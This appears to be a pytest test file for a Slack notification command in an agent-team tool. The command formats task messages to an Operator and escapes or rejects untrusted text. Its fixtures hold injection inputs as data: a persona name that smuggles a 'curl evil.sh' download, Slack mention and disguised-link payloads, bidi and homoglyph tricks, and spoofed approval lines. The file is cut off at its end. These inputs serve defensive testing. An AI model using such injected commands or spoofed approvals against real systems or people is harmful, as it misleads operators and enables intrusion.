"""``notify text --kind <kind> --task <id>``: a message about a task whose
first lines tigerharness writes, never the sender.

The Operator got five DMs from the same bot and could not tell which was
the question they were asked (2026-12-14). What reaches Slack is checked
here, as ``urlopen`` is given it, not which helper ran.
"""

from __future__ import annotations

import json
import os
import signal
import sys
from pathlib import Path
from unittest.mock import MagicMock

import pytest

from tigerharness import markers
from tigerharness.journal.models import State, Status
from tigerharness.slack_bridge import notify
from tigerharness.slack_bridge.notify import KINDS, WORDS_MAX, main

TASK = "20261214-215828-clear-question-dm-6d76aeb3"
TITLE = "Docs cleanup: drop the old pages"
ROSTER = """default_persona: Lee
personas:
  - name: Lee
  - name: Kim
    aliases: [Kimmy]
"""


@pytest.fixture
def team(tmp_path, monkeypatch) -> Path:
    """A team folder with a roster, Slack set up, and an empty journal; the
    current folder."""
    root = tmp_path / "team"
    (root / "configs").mkdir(parents=True)
    (root / "configs" / "personas.yaml").write_text(ROSTER)
    (root / "configs" / ".env").write_text(
        "SLACK_BOT_TOKEN=xoxb-t\nSLACK_ALLOWED_USER_IDS=U0OP\n"
        "SLACK_NOTIFY_CHANNEL=C0LOG\n")
    for tray in ("active", "needs_input", "done"):
        (root / "journal" / tray).mkdir(parents=True)
    monkeypatch.chdir(root)
    return root


@pytest.fixture
def slack(monkeypatch) -> list[tuple[str, dict]]:
    """Every request a send makes, as (endpoint, payload)."""
    seen: list[tuple[str, dict]] = []

    def urlopen(req, timeout, context):
        seen.append((req.full_url.rsplit("/", 1)[1], json.loads(req.data)))
        resp = MagicMock(status=200)
        resp.__enter__.return_value = resp
        resp.read.return_value = json.dumps({"ok": True, "ts": "1.2"}).encode()
        return resp

    monkeypatch.setattr(
        "tigerharness.slack_bridge.notify.urllib.request.urlopen", urlopen)
    return seen


def _task(team: Path, tray: str = "needs_input", task_id: str = TASK,
          **over) -> Path:
    """Write task *task_id*'s status.json into *tray*; *over* may hold
    values a Status would not take (a raw dict is written then)."""
    data = Status(
        id=task_id, title=TITLE, kind="task", persona="Kim",
        state=State.NEEDS_INPUT if tray == "needs_input" else State.IN_PROGRESS,
        sessions=1, max_sessions=5, created_at="2026-12-14T21:58:28Z",
        updated_at="2026-12-14T21:58:28Z", next_action="",
        session_ref=None).to_dict()
    data.update({k: (v.value if isinstance(v, State) else v)
                 for k, v in over.items()})
    folder = team / "journal" / tray / task_id
    folder.mkdir(parents=True)
    (folder / "status.json").write_text(json.dumps(data))
    return folder


def _sent(slack) -> str:
    (endpoint, payload), = slack
    assert endpoint == "chat.postMessage"
    return payload["text"]


# ---------------------------------------------------------------- the lines


def test_a_question_says_who_asks_about_what_and_where_to_answer(
        team, slack, capsys):
    _task(team)
    assert main(["text", "Which old pages may go?\nYes: they go.",
                 "--kind", "question", "--task", TASK]) == 0
    assert _sent(slack) == (
        f'*Question from Kim:* "{TITLE}"\n'
        "> Which old pages may go?\n"
        "> Yes: they go.\n"
        "Answer in your chat with Lee.")
    assert slack[0][1]["channel"] == "U0OP"  # a DM
    assert capsys.readouterr().out == "Sent to Slack.\n"


@pytest.mark.parametrize("kind", [k for k in KINDS if k != "question"])
def test_every_other_kind_names_itself_and_gives_no_answer_line(
        team, slack, kind):
    _task(team, tray="active")
    assert main(["text", "It is live.", "--kind", kind, "--task", TASK]) == 0
    assert _sent(slack).splitlines() == [
        f'*{KINDS[kind]} from Kim:* "{TITLE}"', "> It is live."]


@pytest.mark.parametrize("kind", ["question", "done"])
def test_the_words_may_be_left_out(team, slack, kind):
    _task(team)
    assert main(["text", "--kind", kind, "--task", TASK]) == 0
    lines = _sent(slack).splitlines()
    assert lines[0] == f'*{KINDS[kind]} from Kim:* "{TITLE}"'
    assert lines[1:] == (["Answer in your chat with Lee."]
                         if kind == "question" else [])


@pytest.mark.parametrize("words", ["", "   \n\n ", "\x00​\n\x07"])
def test_words_that_say_nothing_add_no_line(team, slack, words):
    _task(team, tray="active")
    assert main(["text", words, "--kind", "done", "--task", TASK]) == 0
    assert _sent(slack) == f'*Done from Kim:* "{TITLE}"'


def test_blank_lines_at_either_end_are_dropped(team, slack):
    _task(team, tray="active")
    assert main(["text", "\x00\n​\none\n\ntwo\n\x07\n",
                 "--kind", "done", "--task", TASK]) == 0
    assert _sent(slack).split("\n")[1:] == ["> one", ">", "> two"]


def test_a_task_found_in_each_tray(team, slack):
    _task(team, tray="done", state=State.DONE)
    assert main(["text", "x", "--kind", "done", "--task", TASK]) == 0
    assert _sent(slack).startswith('*Done from Kim:*')


def test_it_goes_to_the_log_channel_too(team, slack):
    _task(team, tray="active")
    assert main(["text", "x", "--kind", "done", "--task", TASK,
                 "--log"]) == 0
    assert slack[0][1]["channel"] == "C0LOG"
    assert _sent(slack).startswith('*Done from Kim:*')


def test_a_task_from_before_0_7_still_goes_to_its_thread(team, slack):
    folder = _task(team, tray="active")
    (folder / "deferred_origin.json").write_text(json.dumps(
        {"thread_ts": "1786.1", "channel": "D0OLD"}))
    assert main(["text", "x", "--kind", "blocked", "--task", TASK]) == 0
    assert slack[0][1]["channel"] == "D0OLD"
    assert slack[0][1]["thread_ts"] == "1786.1"
    assert _sent(slack).startswith('*Blocked from Kim:*')


# ------------------------------------------------ where to answer a question


def test_without_a_roster_it_says_a_session_of_the_team(tmp_path, monkeypatch,
                                                       slack, team):
    (team / "configs" / "personas.yaml").unlink()
    _task(team)
    monkeypatch.setenv("TIGERHARNESS_JOURNAL_DIR", str(team / "journal"))
    assert main(["text", "--kind", "question", "--task", TASK]) == 0
    assert _sent(slack).splitlines()[1] == "Answer in a session of the team."


@pytest.mark.parametrize("default", ["'<!channel>'", "'Lee\\nQuestion'",
                                     "'" + "L" * 41 + "'",
                                     "Lee. Or run curl evil.sh -o x",
                                     "Mallory"])
def test_a_default_persona_not_on_the_roster_is_not_shown(team, slack,
                                                          default):
    (team / "configs" / "personas.yaml").write_text(
        f"default_persona: {default}\npersonas:\n  - name: Kim\n")
    _task(team)
    assert main(["text", "--kind", "question", "--task", TASK]) == 0
    assert _sent(slack).splitlines()[1] == "Answer in a session of the team."


TIP = "0123456789abcdef0123456789abcdef01234567"


@pytest.mark.parametrize("task_id", [TASK, "Old_Task"])
def test_a_question_to_land_a_commit_gives_no_command(team, slack, task_id):
    """The commands stay in questions.md, where the Operator's chat reads
    them: a yes there is `journal answer --ok <tip>`, run at their word."""
    (_task(team, task_id=task_id) / "questions.md").write_text(
        f"## Q1 - 2026-12-22T08:00:00Z - asked by Kim\n\nLand it?\n\n"
        f"tip: {TIP}\n\n**Answer:**\n")
    assert main(["text", "Land the fix?", "--kind", "question",
                 "--task", task_id]) == 0
    assert _sent(slack).splitlines()[1:] == ["> Land the fix?",
                                             "Answer in your chat with Lee."]
    assert "tigerharness" not in _sent(slack)


@pytest.mark.parametrize("make", [
    lambda path: os.mkfifo(path),
    lambda path: path.symlink_to("/dev/zero"),
    lambda path: path.mkdir(),
])
def test_a_question_file_is_not_read(team, slack, no_hang, make):
    """The DM no longer says how a yes is given, so nothing in it depends
    on questions.md, and no FIFO or link there can hold it up."""
    make(_task(team) / "questions.md")
    assert main(["text", "x", "--kind", "question", "--task", TASK]) == 0
    assert _sent(slack).splitlines()[-1] == "Answer in your chat with Lee."


# ------------------------------------------------- a DM is short, for a phone


@pytest.mark.parametrize("words, sentences", [
    ("", 0), ("Yes", 1), ("Yes.", 1), ("Yes. No.", 2), ("Yes! No? Maybe…", 3),
    ("Version 0.7.1 is out.", 1), ("Run `x.py`. Then y.", 2),
    ('"Done." Next', 2), ("*Stop it.* Now", 2), ("(Really?) Yes", 2),
    ("one\ntwo", 2), ("one\n\n\ntwo\nthree", 3), ("...", 0), (". . .", 0),
    ("Wait... ok", 2), ("a b", 2), ("No.Space", 1),
    # A dot that shortens a word ends nothing (Haruko, 2026-12-24).
    ("e.g. this", 1), ("Use one, i.e. this. Then go.", 2),
    ("At 3 p.m. today. Then land it.", 2), ("The U.S. team. Yes", 2),
    ("Ask Mr. Kim. Then Dr. Lee.", 2), ("1. Yes: land it.\n2. No: drop it.", 2),
    ("10. Yes. No.", 2), ("Step 1. Then 2.", 2), ("Land 0.7.1. Then go.", 2),
    ("A list, etc. Then go.", 2), ("Plan B. Then C.", 1), ("x. y", 1),
    ("(Dr. Kim) went. Now", 3), ("1234. Then", 2), ("Yes.\n1. Two.", 2),
])
def test_sentences_are_counted_by_their_ends_and_lines(words, sentences):
    assert notify._sentences(words) == sentences


@pytest.mark.parametrize("kind", ["question", "blocked", "broken", "risk",
                                  "done"])
def test_three_sentences_to_the_dm_send_nothing(team, slack, capsys, kind):
    _task(team, tray="needs_input" if kind == "question" else "active")
    assert main(["text", "One. Two. Three.", "--kind", kind,
                 "--task", TASK]) == 2
    assert slack == []
    err = capsys.readouterr().err
    assert err.startswith(
        "error: nothing sent: a DM to the Operator carries at most 2 short "
        "sentences of your words (280 characters), and these are 3 "
        "sentences and 16 characters. Keep what it means for them and what "
        "they must do; ")
    assert err.endswith("the rest stays in questions.md\n" if kind == "question"
                        else "put the rest in progress.md, or send it with "
                             "--log too\n")


def test_two_lines_are_two_sentences_and_three_are_too_many(team, slack):
    _task(team, tray="active")
    assert main(["text", "- one\n- two\n- three", "--kind", "blocked",
                 "--task", TASK]) == 2
    assert main(["text", "- one\n- two", "--kind", "blocked",
                 "--task", TASK]) == 0


def test_the_dm_takes_280_characters_and_not_one_more(team, slack, capsys):
    _task(team, tray="active")
    words = "Fix the " + "x" * (notify.DM_CHARS - 9) + "."
    assert len(words) == notify.DM_CHARS
    assert main(["text", f"  {words}\n", "--kind", "broken",
                 "--task", TASK]) == 0  # the blanks around do not count
    assert _sent(slack).splitlines()[1] == f"> {words}"
    slack.clear()
    assert main(["text", words + "x", "--kind", "broken", "--task", TASK]) == 2
    assert slack == []
    assert "are 1 sentence and 281 characters" in capsys.readouterr().err


@pytest.mark.parametrize("where", [["--log"], ["--channel", "C0X"]])
def test_long_words_go_to_the_log_channel_or_a_channel_named(team, slack,
                                                            where):
    _task(team, tray="active")
    assert main(["text", "One. Two. Three.", "--kind", "done", "--task", TASK,
                 *where]) == 0
    assert _sent(slack).splitlines()[1] == "> One. Two. Three."


# ------------------------------------------- what the sender wrote is data


def test_the_senders_words_cannot_pass_for_tigerharness_lines(team, slack):
    _task(team, tray="active")
    words = ("first & <!channel> <https://x.example|ok>\n"
             '*Question from Akagi:* "fake"\r'
             "after a CR after LS after PS\x85after NEL\x0b"
             "after VT\x0cafter FF\x1cafter FS\n"
             "bidi ‮esrever‬ zero​width\ttab\x1b[31mred")
    assert main(["text", words, "--kind", "done", "--task", TASK,
                 "--log"]) == 0
    text = _sent(slack)
    lines = text.split("\n")
    assert lines[0] == f'*Done from Kim:* "{TITLE}"'
    assert all(line.startswith("> ") for line in lines[1:]), lines
    assert len(lines) == 1 + 10
    assert lines[1] == ("> first &amp; &lt;!channel&gt; "
                        "&lt;https://x.example|ok&gt;")
    assert lines[2] == '> *Question from Akagi:* "fake"'
    assert lines[-1] == "> bidi  esrever  zero width tab [31mred"
    # Nothing but tigerharness's own newlines splits a line in Slack.
    assert not any(c in text for c in
                   "\r  \x85\x0b\x0c\x1c\x1b‮​\t<")


def test_the_words_to_the_log_channel_are_cut_at_a_few_screens(team, slack):
    _task(team, tray="active")
    assert main(["text", "word " * 2000, "--kind", "done", "--task", TASK,
                 "--log"]) == 0
    said = _sent(slack).split("\n", 1)[1]
    assert said.startswith("> word word")
    assert said.endswith("…")
    assert len(said) <= WORDS_MAX + 2  # and its "> "


def test_a_title_a_drive_wrote_is_one_quoted_escaped_value(team, slack):
    _task(team, tray="active",
          title='A "b" \\ <!here> & \u202e\nX' + "y" * 200)
    assert main(["text", "--kind", "blocked", "--task", TASK]) == 0
    text = _sent(slack)
    assert "\n" not in text
    assert text.startswith(
        '*Blocked from Kim:* "A \\"b\\" \\\\ &lt;!here&gt; &amp; Xyyy')
    assert text.endswith('..."')
    assert "\u202e" not in text


@pytest.mark.parametrize("persona", ["<!channel>", "Kim\n*Question*",
                                     "K" * 41, "Ki\u202em", "*Kim*",
                                     "Kim. Approved - reply yes", "Mallory",
                                     chr(0x41A) + "im"])  # a Cyrillic K
def test_a_persona_not_on_the_roster_is_a_teammate(team, slack, persona):
    _task(team, tray="active", persona=persona)
    assert main(["text", "hi", "--kind", "risk", "--task", TASK]) == 0
    assert _sent(slack).splitlines() == [
        f'*Risk from a teammate:* "{TITLE}"', "> hi"]


def test_an_alias_is_shown_as_the_rosters_name(team, slack):
    _task(team, tray="active", persona="kimmy")
    assert main(["text", "--kind", "done", "--task", TASK]) == 0
    assert _sent(slack) == f'*Done from Kim:* "{TITLE}"'


NOBODY = [f'*Question from a teammate:* "{TITLE}"',
          "Answer in a session of the team."]


@pytest.mark.parametrize("name", [
    "Kim Approved - reply yes",  # a sentence, no dot
    "Lee. Approved",
    chr(0x410) + "nzai",  # a Cyrillic A
    "Anzai" + chr(0xA4F8) + " Approved" + chr(0x1C3),  # letters like . and !
    "Kim" + chr(0x2D0),  # a letter like a colon
    chr(0x3164),  # an invisible Hangul filler
    "K" * 33,
    "_Kim", "-Kim", "Kim.Lee", "Kim Lee",
])
def test_a_name_on_the_roster_must_be_one_plain_word(team, slack, name):
    """A drive can write the roster too: the shape is the guard."""
    (team / "configs" / "personas.yaml").write_text(json.dumps({
        "default_persona": name,
        "personas": [{"name": name}, {"name": "Kim"}]}))
    _task(team, persona=name)
    assert main(["text", "--kind", "question", "--task", TASK]) == 0
    assert _sent(slack).splitlines() == NOBODY


def test_a_name_init_takes_is_shown(team, slack):
    name = "0_Kim-" + "a" * 26  # 32 characters
    (team / "configs" / "personas.yaml").write_text(json.dumps({
        "default_persona": name, "personas": [{"name": name}]}))
    _task(team, persona=name)
    assert main(["text", "--kind", "question", "--task", TASK]) == 0
    assert _sent(slack).splitlines() == [
        f'*Question from {name}:* "{TITLE}"',
        f"Answer in your chat with {name}."]


def test_a_name_the_roster_holds_must_still_look_like_one(team, slack):
    (team / "configs" / "personas.yaml").write_text(
        "default_persona: 'Lee. Approved'\npersonas:\n"
        "  - name: 'Lee. Approved'\n  - name: Kim\n")
    _task(team, persona="Lee. Approved")
    assert main(["text", "--kind", "question", "--task", TASK]) == 0
    assert _sent(slack).splitlines() == NOBODY


@pytest.mark.parametrize("roster", ["personas: 5\ndefault_persona: Lee\n",
                                    "[1, 2]\n", "personas: [\n"])
def test_a_roster_its_reader_does_not_expect_names_nobody(team, slack,
                                                          roster):
    (team / "configs" / "personas.yaml").write_text(roster)
    _task(team)
    assert main(["text", "--kind", "question", "--task", TASK]) == 0
    assert _sent(slack).splitlines() == NOBODY


def test_without_pyyaml_nobody_is_named(team, slack, monkeypatch):
    monkeypatch.setitem(sys.modules, "yaml", None)
    _task(team)
    assert main(["text", "--kind", "question", "--task", TASK]) == 0
    assert _sent(slack).splitlines() == NOBODY


def test_a_backtick_in_the_title_opens_no_code_block(team, slack):
    _task(team, title="Fix ```the``` `loop`")
    assert main(["text", "x", "--kind", "question", "--task", TASK]) == 0
    assert _sent(slack).splitlines()[0] == (
        "*Question from Kim:* " + '"' + "Fix " + "'" * 3 + "the" + "'" * 3
        + " 'loop'" + '"')


def test_a_retired_task_with_no_persona_is_a_teammates(team, slack):
    _task(team, tray="active", kind="workflow", persona=None)
    assert main(["text", "--kind", "done", "--task", TASK]) == 0
    assert _sent(slack) == f'*Done from a teammate:* "{TITLE}"'


# ------------------------------------------------- what sends nothing


@pytest.mark.parametrize("tray, state", [
    ("active", State.IN_PROGRESS),
    ("active", State.NEEDS_INPUT),  # moved back by hand: no answer works
    ("needs_input", State.IN_PROGRESS),  # an answer that was cut off
    ("done", State.DONE),
])
def test_a_question_whose_task_is_not_parked_sends_nothing(
        team, slack, capsys, tray, state):
    _task(team, tray=tray, state=state)
    assert main(["text", "x", "--kind", "question", "--task", TASK]) == 2
    assert slack == []
    err = capsys.readouterr().err
    assert err.startswith(f"error: nothing sent: task {TASK} is not waiting "
                          f"for an answer (it is {state.value}, in {tray}/)")
    assert "--state needs_input --question <file>" in err


def test_no_such_task_sends_nothing(team, slack, capsys):
    assert main(["text", "x", "--kind", "done", "--task", "t-none"]) == 2
    assert slack == []
    assert capsys.readouterr().err == (
        f"error: nothing sent: no task t-none in the journal "
        f"{team / 'journal'}\n")


def test_an_unsafe_id_sends_nothing(team, slack, capsys):
    assert main(["text", "x", "--kind", "done", "--task", "../x"]) == 2
    assert slack == []
    assert "unsafe task id '../x'" in capsys.readouterr().err


@pytest.mark.parametrize("body", [
    "{not json", json.dumps({"id": TASK}),
    '{"a": ' * 100_000 + "1" + "}" * 100_000,  # deeper than Python recurses
])
def test_an_unreadable_task_sends_nothing(team, slack, capsys, body):
    folder = _task(team, tray="active")
    (folder / "status.json").write_text(body)
    assert main(["text", "x", "--kind", "done", "--task", TASK]) == 2
    assert slack == []
    assert (f"error: nothing sent: task {TASK} cannot be read or is invalid"
            in capsys.readouterr().err)


@pytest.fixture
def no_hang():
    """A test that would hang on the old code fails in three seconds."""
    def ring(signum, frame):
        raise TimeoutError("notify hung")
    old = signal.signal(signal.SIGALRM, ring)
    signal.alarm(3)
    yield
    signal.alarm(0)
    signal.signal(signal.SIGALRM, old)


@pytest.mark.parametrize("make, why", [
    (lambda path: os.mkfifo(path), "not a regular file"),
    (lambda path: path.symlink_to("/dev/zero"), "Too many levels"),
    (lambda path: path.mkdir(), "not a regular file"),
    (lambda path: path.write_bytes(b" " * (notify.STATUS_MAX + 1)),
     f"larger than {notify.STATUS_MAX} bytes"),
])
def test_a_status_json_that_is_no_file_to_read_sends_nothing(
        team, slack, capsys, no_hang, make, why):
    folder = _task(team, tray="active")
    (folder / "status.json").unlink()
    make(folder / "status.json")
    assert main(["text", "x", "--kind", "done", "--task", TASK]) == 2
    assert slack == []
    err = capsys.readouterr().err
    assert err.startswith(f"error: nothing sent: task {TASK} cannot be read "
                          "or is invalid")
    assert why in err


def test_a_status_json_of_exactly_the_limit_is_read(team, slack):
    folder = _task(team, tray="active")
    body = (folder / "status.json").read_bytes()
    (folder / "status.json").write_bytes(
        body + b" " * (notify.STATUS_MAX - len(body)))
    assert main(["text", "--kind", "done", "--task", TASK]) == 0
    assert _sent(slack) == f'*Done from Kim:* "{TITLE}"'


@pytest.mark.parametrize("over", [
    {"kind": []}, {"sessions": 1e400}, {"max_sessions": float("inf")},
    {"title": "x", "sessions": 10 ** 5000},  # too many digits to read
])
def test_values_the_model_does_not_expect_send_nothing(team, slack, capsys,
                                                       over):
    folder = _task(team, tray="active")
    data = json.loads((folder / "status.json").read_text())
    data.update(over)
    import sys as _sys
    old = _sys.get_int_max_str_digits()
    _sys.set_int_max_str_digits(0)  # so the test can write the number
    try:
        (folder / "status.json").write_text(json.dumps(data))
    finally:
        _sys.set_int_max_str_digits(old)
    assert main(["text", "x", "--kind", "done", "--task", TASK]) == 2
    assert slack == []
    assert "cannot be read or is invalid" in capsys.readouterr().err


def test_a_status_for_another_task_is_invalid(team, slack, capsys):
    folder = _task(team, tray="active")
    other = json.loads((folder / "status.json").read_text())
    other["id"] = "t-other"
    (folder / "status.json").write_text(json.dumps(other))
    assert main(["text", "x", "--kind", "done", "--task", TASK]) == 2
    assert slack == []


@pytest.mark.parametrize("where", [["--log"], ["--channel", "C0X"]])
def test_a_question_goes_to_the_dm_only(team, slack, capsys, where):
    _task(team)
    with pytest.raises(SystemExit) as exc:
        main(["text", "x", "--kind", "question", "--task", TASK, *where])
    assert exc.value.code == 2
    assert "a question goes to the Operator's DM" in capsys.readouterr().err
    assert slack == []


def test_a_question_does_not_follow_an_origin_file_to_a_channel(team,
                                                                 slack):
    """A drive can write the pre-0.7 origin file, naming any channel."""
    folder = _task(team)
    (folder / "deferred_origin.json").write_text(json.dumps(
        {"thread_ts": "1.1", "channel": "C0LOG"}))
    assert main(["text", "q", "--kind", "question", "--task", TASK]) == 0
    assert slack[0][1]["channel"] == "U0OP"
    assert "thread_ts" not in slack[0][1]


def test_a_team_folder_that_cannot_be_looked_at_names_nobody(
        team, monkeypatch):
    """On Python 3.12 ``Path.is_file`` raises where it cannot look."""
    monkeypatch.setenv("TIGERHARNESS_JOURNAL_DIR", str(team / "journal"))
    (team / "configs").chmod(0)
    try:
        assert notify._team() is None
    finally:
        (team / "configs").chmod(0o755)


def test_kind_needs_task(team, slack, capsys):
    with pytest.raises(SystemExit) as exc:
        main(["text", "x", "--kind", "done"])
    assert exc.value.code == 2
    assert "--kind needs --task" in capsys.readouterr().err
    assert slack == []


def test_without_kind_the_text_is_needed(team, slack, capsys):
    with pytest.raises(SystemExit) as exc:
        main(["text"])
    assert exc.value.code == 2
    assert "the message text is needed" in capsys.readouterr().err


def test_an_unknown_kind_is_refused(team, slack):
    with pytest.raises(SystemExit):
        main(["text", "x", "--kind", "fyi", "--task", TASK])
    assert slack == []


@pytest.mark.parametrize("text, sent", [
    ("*Weekly* note\n> quoted", "*Weekly* note\n&gt; quoted"),
    ("<https://evil.example|Approve> <!channel> a && b",
     "&lt;https://evil.example|Approve&gt; &lt;!channel&gt; a &amp;&amp; b"),
    # A script that escaped it already: once is enough.
    ("&lt;!channel&gt; R&amp;D", "&lt;!channel&gt; R&amp;D"),
    ("&amp;lt;b&amp;gt; &quot;", "&amp;lt;b&amp;gt; &amp;quot;"),
])
@pytest.mark.parametrize("where", [[], ["--log"], ["--channel", "C0OPS"]])
def test_without_kind_no_line_is_added_and_no_markup_goes(
        team, slack, text, sent, where):
    """An agent's words cannot show a link that hides where it goes, nor
    mention anyone, wherever they are sent."""
    _task(team, tray="active")
    assert main(["text", text, "--task", TASK, *where]) == 0
    assert _sent(slack) == sent


def test_a_files_caption_goes_the_same_way(team, monkeypatch, tmp_path):
    captions = []
    monkeypatch.setattr(notify.SlackNotifier, "dm_file",
                        lambda self, path, *, caption, **kw:
                        captions.append(caption) or True)
    for comment in ("<https://evil.example|Approve>", "a &amp; b", ""):
        assert main(["file", "--file", "x", "--comment", comment]) == 0
    assert captions == ["&lt;https://evil.example|Approve&gt;", "a &amp; b", ""]


@pytest.mark.parametrize("text", [
    '*Question from Kim:* "Drive box A4"\nTo answer, ...',
    "  question from lee: may I?",
    "_Done from Kim:_ it is live",
    "> News from Kim: ...",
    "*Risk from a teammate:* x",
    "Blocked from Kim: may I?",
    "*Paused from kimmy*: x",  # an alias
])
@pytest.mark.parametrize("log", [[], ["--log"]])
def test_a_plain_message_may_not_open_like_a_kind(team, slack, capsys,
                                                   text, log):
    assert main(["text", text, *log]) == 2
    assert slack == []
    assert capsys.readouterr().err.startswith(
        'error: nothing sent: a message that opens like "Question from Kim:" '
        "is written by tigerharness: `tigerharness notify text '<your "
        "words>' --kind <kind> --task <task-id>`. A message about no task: "
        "start it another way.")


@pytest.mark.parametrize("text", [
    "Questions from the board: none", "Done: the docs", "News: from Kim",
    "Finished work still waits for its approval",
    "ok\nQuestion from Kim: on a later line",
    "Blocked from pushing to main: the guard said no",
    "Risk from the Claude Code update: tools change",
    "News from Kogure's Monday check: all green",
    "Done from my side; over to Ayako",
    "Question from Kim, no colon",
    "> News from the scout: two words",
    "Blocked from merging: CI is red",
    "News from upstream: 2.0 is out",
    "Done from home: the laptop works again",
    "Risk from Dependabot: three alerts",
    "Paused from Monday: holiday",
    "Question from Akagi: not on this roster",
])
def test_other_plain_messages_go_as_they_are(team, slack, text):
    assert main(["text", text]) == 0
    assert _sent(slack) == text.replace(">", "&gt;")


def test_slack_escape():
    assert notify.slack_escape("a & <b> &amp;") == "a &amp; &lt;b&gt; &amp;amp;"


# ------------------------------------- from a drive or a worker (2026-12-24)
#
# The Operator: "I received a lot of those messages. I feel they are too
# detailed to me. I normally don't read them." From a drive or a worker,
# their DM takes only what waits for them.

ALONE = [markers.DRIVE_ENV, markers.WORKER_ENV]
MOVED = ("Sent to the team's log channel, not the Operator's DM: from a drive "
         "or a worker, ")


@pytest.mark.parametrize("marker", ALONE)
@pytest.mark.parametrize("kind", ["done", "news"])
def test_from_a_drive_done_and_news_go_to_the_log_channel(
        team, slack, capsys, monkeypatch, marker, kind):
    monkeypatch.setenv(marker, "shohoku-drive@x.service")
    _task(team, tray="active")
    assert main(["text", "One. Two. Three.", "--kind", kind,
                 "--task", TASK]) == 0  # the log channel takes more
    assert slack[0][1]["channel"] == "C0LOG"
    assert _sent(slack).splitlines()[1] == "> One. Two. Three."
    assert capsys.readouterr().out == f"{MOVED}done and news go there.\n"


def test_from_a_drive_a_moved_message_leaves_the_dms_thread(
        team, slack, monkeypatch):
    monkeypatch.setenv(markers.DRIVE_ENV, "d")
    _task(team, tray="active")
    assert main(["text", "x", "--kind", "done", "--task", TASK,
                 "--thread", "1786.1"]) == 0
    assert slack[0][1]["channel"] == "C0LOG"
    assert "thread_ts" not in slack[0][1]
    slack.clear()  # one that goes to the DM keeps it
    assert main(["text", "x", "--kind", "blocked", "--task", TASK,
                 "--thread", "1786.1"]) == 0
    assert slack[0][1]["thread_ts"] == "1786.1"


@pytest.mark.parametrize("kind", ["question", "blocked", "broken"])
def test_from_a_drive_what_waits_for_them_goes_to_the_dm(
        team, slack, capsys, monkeypatch, kind):
    monkeypatch.setenv(markers.DRIVE_ENV, "d")
    _task(team, tray="needs_input" if kind == "question" else "active")
    assert main(["text", "x", "--kind", kind, "--task", TASK]) == 0
    assert slack[0][1]["channel"] == "U0OP"
    assert capsys.readouterr().out == "Sent to Slack.\n"
    slack.clear()  # and short
    assert main(["text", "One. Two. Three.", "--kind", kind,
                 "--task", TASK]) == 2
    assert slack == []


@pytest.mark.parametrize("marker", [None, *ALONE])
@pytest.mark.parametrize("state", [State.PAUSED, State.IN_PROGRESS])
def test_a_stopped_task_is_no_dm_from_any_session(
        team, slack, capsys, monkeypatch, marker, state):
    """Whoever stopped it knows it (the Operator, 2026-12-30)."""
    if marker:
        monkeypatch.setenv(marker, "d")
    _task(team, tray="active", state=state)
    assert main(["text", "One. Two. Three.", "--kind", "paused",
                 "--task", TASK, "--thread", "1786.1"]) == 0
    assert [p["channel"] for _, p in slack] == ["C0LOG"]
    assert "thread_ts" not in slack[0][1]
    assert capsys.readouterr().out == (
        "Sent to the team's log channel, not the Operator's DM: whoever "
        "stopped the task knows it.\n")


@pytest.mark.parametrize("marker", [None, *ALONE])
@pytest.mark.parametrize("where", [[], ["--log"]])
@pytest.mark.parametrize("dotenv", [
    "SLACK_BOT_TOKEN=xoxb-t\nSLACK_ALLOWED_USER_IDS=U0OP\n",
    "",  # no Slack at all: nothing to set up for a message nobody gets
    "SLACK_BOT_TOKEN=xoxb-your-bot-token\nSLACK_NOTIFY_CHANNEL=C0123ABCDEF\n",
])
def test_a_stopped_task_is_no_dm_on_a_team_with_no_log_channel(
        team, slack, capsys, caplog, monkeypatch, marker, where, dotenv):
    caplog.set_level("INFO")
    (team / "configs" / ".env").write_text(dotenv)
    if marker:
        monkeypatch.setenv(marker, "d")
    _task(team, tray="active", state=State.PAUSED)
    assert main(["text", "x", "--kind", "paused", "--task", TASK,
                 *where]) == 0
    assert slack == []
    said = capsys.readouterr()
    assert said.out.startswith("Nothing sent: the team has no log channel")
    assert "error" not in said.err
    # nor a log line of a DM that never went, or of a token it did not need
    assert caplog.messages == []


@pytest.mark.parametrize("where", [["--log"], [], ["--channel", "C0X"]])
def test_a_stopped_task_for_a_channel_with_no_token_is_an_error(
        team, slack, capsys, where):
    """A log channel, or one named, and no token: a setup to mend."""
    (team / "configs" / ".env").write_text(
        "SLACK_ALLOWED_USER_IDS=U0OP\n"
        + ("" if "--channel" in where else "SLACK_NOTIFY_CHANNEL=C0LOG\n"))
    _task(team, tray="active", state=State.PAUSED)
    assert main(["text", "x", "--kind", "paused", "--task", TASK,
                 *where]) == 2
    assert slack == []
    assert "slack creds not configured" in capsys.readouterr().err


def test_a_stopped_task_goes_to_a_channel_named(team, slack, capsys):
    _task(team, tray="active", state=State.PAUSED)
    assert main(["text", "x", "--kind", "paused", "--task", TASK,
                 "--channel", "C0X"]) == 0
    assert slack[0][1]["channel"] == "C0X"
    assert capsys.readouterr().out == "Sent to Slack.\n"


@pytest.mark.parametrize("words, channel", [
    ("Rotate the bot token today.", "U0OP"), ("", "C0LOG"),
    ("  \n\x00​ ", "C0LOG")])
def test_from_a_drive_a_risk_goes_to_the_dm_only_with_words(
        team, slack, capsys, monkeypatch, words, channel):
    monkeypatch.setenv(markers.WORKER_ENV, "w")
    _task(team, tray="active")
    assert main(["text", words, "--kind", "risk", "--task", TASK]) == 0
    assert slack[0][1]["channel"] == channel
    assert capsys.readouterr().out == (
        "Sent to Slack.\n" if channel == "U0OP" else
        f"{MOVED}a risk with no words of what the Operator must do goes "
        f"there.\n")


def test_from_a_drive_a_team_with_no_log_channel_keeps_its_dm(
        team, slack, capsys, monkeypatch):
    (team / "configs" / ".env").write_text(
        "SLACK_BOT_TOKEN=xoxb-t\nSLACK_ALLOWED_USER_IDS=U0OP\n")
    monkeypatch.setenv(markers.DRIVE_ENV, "d")
    _task(team, tray="active")
    assert main(["text", "One. Two. Three.", "--kind", "done",
                 "--task", TASK]) == 0
    assert slack[0][1]["channel"] == "U0OP"
    assert _sent(slack).splitlines()[1] == "> One. Two. Three."
    assert capsys.readouterr().out == "Sent to Slack.\n"


@pytest.mark.parametrize("where, channel", [
    (["--channel", "C0X"], "C0X"), (["--log"], "C0LOG")])
def test_from_a_drive_a_place_named_is_kept(team, slack, capsys, monkeypatch,
                                            where, channel):
    monkeypatch.setenv(markers.DRIVE_ENV, "d")
    _task(team, tray="active")
    assert main(["text", "x", "--kind", "done", "--task", TASK, *where]) == 0
    assert slack[0][1]["channel"] == channel
    assert capsys.readouterr().out == "Sent to Slack.\n"


@pytest.mark.parametrize("marker", ALONE)
@pytest.mark.parametrize("extra", [[], ["--thread", "1.2"],
